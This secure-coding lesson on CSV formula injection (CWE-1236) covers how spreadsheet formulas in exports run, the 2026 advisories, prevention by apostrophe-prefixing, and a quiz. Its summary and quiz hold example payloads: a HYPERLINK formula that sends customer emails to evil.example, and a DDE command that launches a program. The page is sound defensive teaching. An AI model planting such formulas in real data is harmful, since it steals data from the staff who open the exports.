<!--
  Sources:
  https://cwe.mitre.org/data/definitions/1236.html (Improper Neutralization of Formula Elements in a CSV File)
  https://owasp.org/www-community/attacks/CSV_Injection, read from its source
    https://github.com/OWASP/www-community/blob/master/pages/attacks/CSV_Injection.md (trigger characters = + - @ tab CR LF and the
    full-width forms; prefix with ' and quote every field; Excel may drop the escape when the file is saved and re-opened)
  http://georgemauer.net/2017/10/07/csv-injection.html (George Mauer, "The Absurdly Underestimated Dangers of CSV Injection", 2017)
  https://github.com/adaltas/node-csv/blob/master/packages/csv-stringify/lib/api/index.js (escape_formulas: prefixes ' to = + @ tab CR,
    the full-width forms U+FF1D U+FF0B U+FF0D U+FF20, and - unless the field is a number)
  https://github.com/JoshClose/CsvHelper/blob/master/docs/pages/writing.md ("Spreadsheet formulas": Injection / InjectionCharacters "=@+-\t\r";
    docs/releases/v29.0.0/migration.md: InjectionOptions replaced SanitizeForInjection in v29;
    docs/releases/v34.0.0/migration.md: v33's InjectionOptions = None/Escape/Strip/Exception became Injection = CsvInjection.*;
    src/CsvHelper/CsvWriter.cs at tag v33.1.0: WriteField(string, bool) runs SanitizeForInjection on every field, converted numbers
    included; v34's docs: "Numbers ... that the writer formats itself cannot be formulas, so a negative number stays a number")
  https://openpyxl.readthedocs.io/ (a str cell value that starts with "=" is stored as a formula; openpyxl 3.1.5 cell.py:
    len(value) > 1 and value.startswith("=") sets data_type "f")
  https://support.google.com/docs/answer/12188454 (Sheets shows a warning and needs "Allow access" before IMPORTXML, IMAGE etc. fetch)
  https://learn.microsoft.com/en-us/office/troubleshoot/excel/security-settings (DDE server launch disabled by default since the
    January 2022 Excel update)
  2026 advisories, checked in the GitHub Advisory Database (github.com/github/advisory-database): CVE-2026-89246 / GHSA-2w9g-fhjg-9xh3
  (WWBN AVideo myComments.download.php, authenticated users, opened by admins or video owners), CVE-2026-126289 / GHSA-h5m9-m957-rxww
  (NocoDB before 2026.06.1: low-privileged collaborators or unauthenticated public-form submitters), CVE-2026-109396 / GHSA-w4v5-q3gm-mcf9
  (Thelia before 3.1.2 and 3.2.x before 3.2.1: unauthenticated registration, checkout or newsletter fields), GHSA-xf4v-w5x5-pv79 (Spree
  5.2.0-5.4.2 customer export, public registration, fixed in 5.2.8 / 5.3.6 / 5.4.3).
-->
# CWE-1236
order: 46
name: Improper Neutralization of Formula Elements in a CSV File
short: CSV Formula Injection
category: Injection

## Summary
Lots of applications have an "Export to CSV" button: support tickets, customer lists, orders, audit logs. CSV looks like harmless plain text, but nobody reads it as plain text. People open it in Excel, LibreOffice Calc or Google Sheets, and a spreadsheet treats a cell that starts with `=`, `+`, `-` or `@` as a **formula** and runs it (unless it is just a number, such as `-5`). If a user-controlled value (a name, a ticket subject, a comment) ends up in the file unchanged, the person who submitted it decides what runs on the computer of whoever opens the export.

A walk-through: a customer opens a support ticket with the subject `=HYPERLINK("https://evil.example/?d="&B2&","&B3&","&B4,"Ticket attachment")`. Weeks later, a support manager exports all tickets to CSV and opens the file in Excel. That cell doesn't show the text: it shows a link labelled *Ticket attachment*. The formula has already pulled the customer email addresses from cells `B2`, `B3` and `B4` into the URL, and clicking the link sends them to the attacker. Other payloads fetch a URL as soon as the sheet opens (`=IMAGE(...)` and `=IMPORTXML(...)` in Google Sheets, after it asks for permission), and in older or misconfigured Excel installs Dynamic Data Exchange (`=cmd|' /C calc'!A0`) could start a program.

Correct CSV quoting doesn't help. `"=1+1"`, with quotes, is still a formula once the spreadsheet has removed the quotes. The data is fine inside your application; it only becomes dangerous in the spreadsheet. So, as with XSS, the fix belongs where the output is produced: when you write a text cell that starts with one of the trigger characters, put a single quote `'` in front of it so the spreadsheet shows it as text.

## Impact
The victim is usually someone trusted, such as an admin, an accountant or a support lead, and the file comes from your own system, so they trust it. A formula can copy other cells of the sheet (often the whole customer list) into a link or a web request, put convincing phishing links into a trusted report, or show misleading values. With legacy features such as DDE or old macro settings it can even run commands. Spreadsheet vendors treat formulas in a file as a feature rather than a bug, so preventing this is up to the application that writes the file.

The attacker only needs a field that ends up in an export, and that is often a field anyone on the internet can fill. Advisories published in 2026 include WWBN AVideo (CVE-2026-89246: comments starting with `=`, `+`, `-` or `@` ran when a video owner or admin opened the comment export), NocoDB (CVE-2026-126289: public form submissions planted formulas in table exports), Thelia (CVE-2026-109396: registration, checkout and newsletter fields went straight into back-office exports) and Spree (GHSA-xf4v-w5x5-pv79: the customer export, reachable through public sign-up).

## Prevention
- Neutralize at export time: if a text cell starts with `=`, `+`, `-`, `@`, a tab or a carriage return (and ideally the full-width forms `＝ ＋ － ＠`; OWASP's current list also adds line feed), put a single quote `'` in front of it. Apply this to every user-influenced column, including names, emails and free text.
- Let the CSV library do it where it can: csv-stringify `escape_formulas: true` (Node.js), CsvHelper `InjectionOptions.Escape` (v29–33, which also prefixes negative numbers) or `Injection = CsvInjection.Escape` (v34+, text only) in .NET. Python's `csv`, Go's `encoding/csv`, Java's Commons CSV and most hand-written writers have no such option, so use one small shared helper for every export.
- Still quote and escape fields properly (`"` doubled, separators and newlines inside quotes): use a real CSV writer, not string concatenation, so a value can't break out of its cell and start a new one.
- Keep numbers as numbers: escape text fields only, so `-5` stays a number. A real phone number like `+46 70…` or a name like `-Anna-` gets a `'` too, which some spreadsheets display and any program reading the CSV sees; that is the accepted trade-off.
- Know the limit: the prefix protects the file you produce, not later copies. OWASP warns that Excel can drop the escape when someone saves the file and opens it again, so the formula becomes live once more. Treat exports that were edited and re-saved as untrusted.
- Input validation can't be the main defence: legitimate names, addresses and comments contain `-`, `+`, `=` and `@`. Encode on output, the same way you handle HTML.
- If you generate `.xlsx` instead, write user data as typed string cells. Check what your library does: openpyxl, for example, stores any string that starts with `=` as a formula.

## Quiz
Q: Why does a CSV export become dangerous when a customer's name is `=HYPERLINK("https://evil.example/?x="&A2,"Open")`?
- [ ] CSV files can contain executable macros
- [x] Spreadsheet programs run any cell that starts with `=` as a formula when the file is opened
- [ ] The comma inside the value corrupts the file
> CSV has no code of its own; the risk is the program that opens it. Excel, Calc and Sheets interpret a leading `=` (and `+`, `-`, `@`) as the start of a formula and run it.

Q: The export uses a proper CSV writer that wraps every field in double quotes. Is it protected?
- [ ] Yes, quoted fields are always treated as text
- [x] No, the spreadsheet removes the CSV quotes and still runs `=1+1` as a formula
- [ ] Only if the file is saved with a `.txt` extension
> CSV quoting only tells the parser where a field begins and ends. Once the quotes are gone the content is evaluated as usual, so you still need to neutralize the leading formula characters.

Q: Which output change is the standard fix?
- [ ] Remove every `=` from user input when it is saved
- [ ] HTML-encode every field in the export
- [x] Put a `'` in front of text cells that start with `=`, `+`, `-`, `@`, tab or CR
> The leading apostrophe makes the spreadsheet show the value as text. Removing characters on input damages legitimate data and misses the other trigger characters, and HTML encoding means nothing to a spreadsheet.

Q: Why should the prefix be applied to text fields only, not to numeric columns?
- [x] So that negative numbers like `-5` stay numbers that can be summed
- [ ] Because numbers can never contain a `-`
- [ ] Because the apostrophe makes the file invalid CSV
> A numeric `-5` that your code formats itself can't be a formula, but turning it into `'-5` makes it text. csv-stringify (and CsvHelper from version 34) checks the value's type for this reason.

Q: Who is usually the victim of CSV formula injection?
- [ ] The attacker who typed the payload
- [ ] The database server that stores the value
- [x] The staff member who exports the data and opens it in a spreadsheet
> The payload does nothing inside the application. It runs on the desktop of whoever opens the export, often an administrator with a full customer list in the same sheet.
